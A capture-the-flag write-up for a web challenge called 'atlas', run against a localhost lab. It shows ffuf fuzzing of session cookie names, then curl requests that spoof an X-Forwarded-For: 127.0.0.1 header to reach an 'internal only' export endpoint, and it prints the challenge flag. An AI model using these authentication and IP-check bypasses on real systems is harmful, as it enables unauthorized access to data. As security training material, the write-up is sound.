# atlas Writeup

*web: medium*

## 1. Initial Recon

need to access dashboard but needs a session.
a hint said middleware checks the session before routing.
this might hint about a session cookie.

![atlas home](screenshots/01-home.png)

checked devtools storage and it did indeed have a cookie row.

## 2. Cookie Name Fuzzing

atfter checking every nook of the application, there was no cookie name hinted anywhere. so i pivoted to fuzzing the cookie name with a wordlist of general cookie names

```
$ ffuf -u "http://localhost:8108/dashboard" -H "Cookie: FUZZ=104fd866c12d5520ea2db368d67622c4" -w ./cookie_names.txt -fc 307

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://localhost:8108/dashboard
 :: Wordlist         : FUZZ: /home/kali/Documents/CTF/ReCTF/atlas/cookie_names.txt
 :: Header           : Cookie: FUZZ=104fd866c12d5520ea2db368d67622c4
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 307
________________________________________________

atlas_session           [Status: 200, Size: 1369, Words: 109, Lines: 25, Duration: 15ms]
_atlas_session          [Status: 200, Size: 1369, Words: 109, Lines: 25, Duration: 8ms]
__atlas_session         [Status: 200, Size: 1369, Words: 109, Lines: 25, Duration: 13ms]
:: Progress: [151/151] :: Job [1/1] :: 56 req/sec :: Duration: [0:00:02] :: Errors: 0 ::
```

we found that `atlas_session` is a cookie name that is accepted. the cookie value was not validated since the test was the default cookie value

## 3. Dashboard Recon

we can see that we are signed in as ops@atlas.local with 2 projects and a data export endpoint

![dashboard](screenshots/02-dashboard.png)

Data export

Nightly exports are served by the internal route, callable only from the load balancer.

```
GET /api/internal/export
```

It checks the request came from 127.0.0.1.

the hint states that te endpoint checks whether the request came from the ip 127.0.0.1, so i guess we need to trick the server into believing we came from 127.0.0.1 before we can access the endpoint

## 4. Endpoint Testing

```
$ curl -b "atlas_session=123" http://localhost:8108/api/internal/export 
{"error": "internal only", "hint": "x-forwarded-for"}
```

![export denied, hint x-forwarded-for](screenshots/03-export-denied.png)

i tested curling the endpoint with only the cookie and got this response hinting "x-forwared-for"
this proves my earlier hypothesis where we need to trick the server and this response leads us to header spoofing with x-forwarded-for

```
$ curl -b "atlas_session=123" http://localhost:8108/api/internal/export -H "X-Forwarded-For: 127.0.0.1" 
{"export": "rectf26{m1ddl3w4r3_15_n0t_4_b0und4ry}"}
```

![export with x-forwarded-for](screenshots/04-export-flag.png)

after adding the header, we get the response above with the flag

WWW
